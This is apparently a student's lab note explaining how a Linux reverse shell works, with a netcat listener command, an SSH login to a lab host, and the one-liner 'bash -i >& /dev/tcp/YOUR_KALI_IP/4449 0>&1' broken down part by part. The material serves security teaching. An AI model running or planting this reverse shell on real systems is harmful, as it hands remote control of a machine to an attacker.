# Lab

## Reverse Shell on linux

A reverse shell is when you trick a target machine into initiating a connection back to the attacker, rather than the attacker connecting to the target. This bypasses firewall restrictions because outbound (egress) traffic is typically allowed, while inbound (ingress) connections are often blocked

### Start nc listener on kali

`nc` (netcat) is a networking utility that can listen for incoming TCP/UDP connections on a specified port. When used as a listener (`nc -lvnp PORT`), it acts like an open "phone waiting to receive a call" — so when the target machine executes the reverse shell, it connects back to that waiting listener, giving you an interactive session.

```bash
nc -lvnp 4449
```

### Rocky 

#### SSH 

```bash
ssh connor.mccracken@cyber.local@10.0.17.200
```

cyber.local credentials

#### Run the reverse shell

```bash
bash -i >& /dev/tcp/YOUR_KALI_IP/4449 0>&1
```



* `bash -i`| Launch an interactive bash shell    
* `>& `| Redirect stdout + stderr into that TCP connection  
   * `stdout` — normal results coming out
   * `stderr` — error messages coming out
* `/dev/tcp/IP/PORT` | A bash trick — opens a TCP connection to that IP and port
* `0>&1` | Redirect stdin from that same TCP connection
   * `stdin` — keyboard/commands going in

